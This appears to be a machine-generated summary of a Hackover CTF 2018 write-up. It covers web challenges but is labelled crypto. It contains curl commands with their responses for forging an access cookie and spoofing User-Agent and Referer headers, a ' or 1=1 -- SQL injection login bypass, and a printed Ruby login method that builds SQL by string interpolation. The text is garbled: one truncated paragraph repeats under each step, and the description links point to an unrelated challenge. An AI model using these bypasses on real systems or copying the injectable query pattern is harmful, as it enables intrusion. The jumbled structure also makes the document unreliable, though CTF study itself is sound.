# Hackover CTF 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3D2F607DFC479DD2`
> Repository: balsn/ctf_writeup
> Original path: 20181006-hackoverctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20181006-hackoverctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** 20181006 Hackoverctf
**Difficulty:** 

## Description

https://github.com/sasdf/ctf-tasks-writeup/tree/master/writeup/2018/HackOver/rev/flagmaker

## Concept

https://github.com/sasdf/ctf-tasks-writeup/tree/master/writeup/2018/HackOver/rev/flagmaker

## Objective

Reproduce the documented solution for Hackover CTF 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- cyberware
- cyberware (command 2)
- cyberware (command 3)
- ez web

## Tools

curl, python, file, john, strace, git

## Phases

### analysis: cyberware

(bookgin) We are given a webserver, which we can read some files in the directory. How about reading other directories? After a few tests, I think the backend it's probably heavilty WAFed. For example, if we have a trailing slash: Or the path starts with dot: The filtering rules are listed below: 1. if len(path) == 1: path will be replaced to / 2. if len(path) > 1: the last character of the path cannot be / 3. The path cannot start with /. Actually I even write a fuzzing script, trying to use a

```bash
curl 'http://cyberware.ctf.hackover.de:1337/fox.txt/' -sD -
HTTP/1.1 403 You shall not list!
Server: Linux/cyber
Date: Fri, 05 Oct 2018 20:38:38 GMT
Content-type: text/cyber

Protected by Cyberware 10.1
```

### analysis: cyberware (command 2)

(bookgin) We are given a webserver, which we can read some files in the directory. How about reading other directories? After a few tests, I think the backend it's probably heavilty WAFed. For example, if we have a trailing slash: Or the path starts with dot: The filtering rules are listed below: 1. if len(path) == 1: path will be replaced to / 2. if len(path) > 1: the last character of the path cannot be / 3. The path cannot start with /. Actually I even write a fuzzing script, trying to use a

```bash
curl 'http://cyberware.ctf.hackover.de:1337/.a' -sD -
HTTP/1.1 403 Dots are evil
Server: Linux/cyber
Date: Fri, 05 Oct 2018 21:07:18 GMT
Content-type: text/cyber

Protected by Cyberware 10.1
```

### analysis: cyberware (command 3)

(bookgin) We are given a webserver, which we can read some files in the directory. How about reading other directories? After a few tests, I think the backend it's probably heavilty WAFed. For example, if we have a trailing slash: Or the path starts with dot: The filtering rules are listed below: 1. if len(path) == 1: path will be replaced to / 2. if len(path) > 1: the last character of the path cannot be / 3. The path cannot start with /. Actually I even write a fuzzing script, trying to use a

```python
from itertools import product
for i in product(*[['.', '/', './', '../', 'cat.txt'] for _ in range(4)]):
   ...
```

### analysis: ez web

(bookgin) The challenge only shows under construction in the index page. There is nothing interesting in the website...... I'm at a loss in the beginnning and I don't know what to do next. Maybe try to profile the backend. Visiting http://ez-web.ctf.hackover.de:8080/abc shows the following error page: The backend seems to be Spring Boot. Then, nothing interesting. Then I think it's time to use some scanner: DirBuster to burst the path. I always use scanner in a very low request rate(1-2 requests

Documented artifact:
Whitelabel Error Page

This application has no explicit mapping for /error, so you are seeing this as a fallback.
Thu Oct 11 01:39:16 GMT 2018
There was an unexpected error (type=Not Found, status=404).
No message available

**Expected:** shows under construction in the index page.

### analysis: ez web (command 2)

(bookgin) The challenge only shows under construction in the index page. There is nothing interesting in the website...... I'm at a loss in the beginnning and I don't know what to do next. Maybe try to profile the backend. Visiting http://ez-web.ctf.hackover.de:8080/abc shows the following error page: The backend seems to be Spring Boot. Then, nothing interesting. Then I think it's time to use some scanner: DirBuster to burst the path. I always use scanner in a very low request rate(1-2 requests

```bash
curl http://ez-web.ctf.hackover.de:8080/flag/flag.txt -sD -
HTTP/1.1 200
Set-Cookie: isAllowed=false
Content-Type: text/plain;charset=UTF-8
Content-Length: 219
Date: Thu, 11 Oct 2018 01:42:48 GMT

	
		Restricted Access
	
	
		You do not have permission to enter this Area. A mail has been sent to our Admins.You shall be arrested shortly.
```

**Expected:** shows under construction in the index page.

### analysis: ez web (command 3)

(bookgin) The challenge only shows under construction in the index page. There is nothing interesting in the website...... I'm at a loss in the beginnning and I don't know what to do next. Maybe try to profile the backend. Visiting http://ez-web.ctf.hackover.de:8080/abc shows the following error page: The backend seems to be Spring Boot. Then, nothing interesting. Then I think it's time to use some scanner: DirBuster to burst the path. I always use scanner in a very low request rate(1-2 requests

```bash
curl 'http://ez-web.ctf.hackover.de:8080/flag/flag.txt' --cookie "isAllowed=true"
<REDACTED_FLAG>
```

**Expected:** shows under construction in the index page.

### analysis: i-love-heddha

(bookgin) The challenge is almost the same as the last one. Starting with: It's definitely user-agent: It's referer, and then get the flag! It's worth to mention here: after the problem released, it takes only about a few minutes and one team got the firstblood. Therfore, this problem should be intuitive and easy to tackle. On the contrary, we will stay away from some challenges that few teams solved, and those teams are not in top 30. This probably means the challenge itself is poorly designed,

```bash
curl 'http://{target_ip}:8080/flag/flag.txt' -sD - --cookie 'isAllowed=true'
HTTP/1.1 200
Content-Type: text/plain;charset=UTF-8
Content-Length: 175
Date: Thu, 11 Oct 2018 01:46:47 GMT

	
		Wrong Browser detected
	
	
		You are using the wrong browser, 'Builder browser 1.0.1' is required
```

### analysis: i-love-heddha (command 2)

(bookgin) The challenge is almost the same as the last one. Starting with: It's definitely user-agent: It's referer, and then get the flag! It's worth to mention here: after the problem released, it takes only about a few minutes and one team got the firstblood. Therfore, this problem should be intuitive and easy to tackle. On the contrary, we will stay away from some challenges that few teams solved, and those teams are not in top 30. This probably means the challenge itself is poorly designed,

```bash
curl 'http://{target_ip}:8080/flag/flag.txt' --cookie 'isAllowed=true' -H 'User-Agent: Builder browser 1.0.1'

	
		Almost
	
	
		You are refered from the wrong location hackover.18 would be the correct place to come from.
```

### analysis: i-love-heddha (command 3)

(bookgin) The challenge is almost the same as the last one. Starting with: It's definitely user-agent: It's referer, and then get the flag! It's worth to mention here: after the problem released, it takes only about a few minutes and one team got the firstblood. Therfore, this problem should be intuitive and easy to tackle. On the contrary, we will stay away from some challenges that few teams solved, and those teams are not in top 30. This probably means the challenge itself is poorly designed,

```bash
curl -s 'http://{target_ip}:8080/flag/flag.txt' --cookie 'isAllowed=true' -H 'User-Agent: Builder browser 1.0.1' --referer 'hackover.18' | base64 -d
<REDACTED_FLAG>
```

### analysis: who knows john dows?

(bookgin) You know nothing, Jon Snow - Ygritte We are given a website and a Github link to the source code https://github.com/h18johndoe/user_repository/blob/master/user_repo.rb. If we have a correct phone or email, we can easily perform a SQL injection. It's hard to come out a way to guess the phone, but the email is usually public. Maybe we can take a look at the git commit: Just try all of them. The correct mail is john_doe@notes.h18, and then we simply login with ' or 1=1 -- SQL injection. N

```ruby
class UserRepo

  def initialize(database)
    @database = database
    @users = database[:users]
  end

  def login(identification, password)
    hashed_input_password = hash(password)
    query = "select id, phone, email from users where email = '#{identification}' and password_digest = '#{hashed_input_password}' limit 1"
    puts "SQL executing: '#{query}'"
    @database[query].first if user_exists?(identification)
  end

  def user_exists?(identification)
    !get_user_by_identification(identification).nil?
  end

  private

  def get_user_by_identification(identification)
    @users.where(phone: identification).or(email: identification).first
  end

  def hash(password)
    password.reverse
  end

end
```

### analysis: who knows john dows? (command 2)

(bookgin) You know nothing, Jon Snow - Ygritte We are given a website and a Github link to the source code https://github.com/h18johndoe/user_repository/blob/master/user_repo.rb. If we have a correct phone or email, we can easily perform a SQL injection. It's hard to come out a way to guess the phone, but the email is usually public. Maybe we can take a look at the git commit: Just try all of them. The correct mail is john_doe@notes.h18, and then we simply login with ' or 1=1 -- SQL injection. N

```bash
git log
commit b26aed283d56c65845b02957a11d90bc091ac35a (HEAD -> master, origin/master, origin/HEAD)
Author: John Doe 
Date:   Tue Oct 2 23:55:57 2018 +0200

    Add login method

commit 5383fb4179f1aec972c5f2cc956a0fee07af353a
Author: John Doe 
Date:   Tue Oct 2 23:04:13 2018 +0200

    Add methods

commit 2d3e1dc0c5712efd9a0c7a13d2f0a8faaf51153c
Author: John Doe 
Date:   Tue Oct 2 23:02:26 2018 +0200

    Add dependency injection for database

commit 3ec70acbf846037458c93e8d0cb79a6daac98515
Author: John Doe 
Date:   Tue Oct 2 23:01:30 2018 +0200

    Add user repo class and file
```

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20181006-hackoverctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20181006-hackoverctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
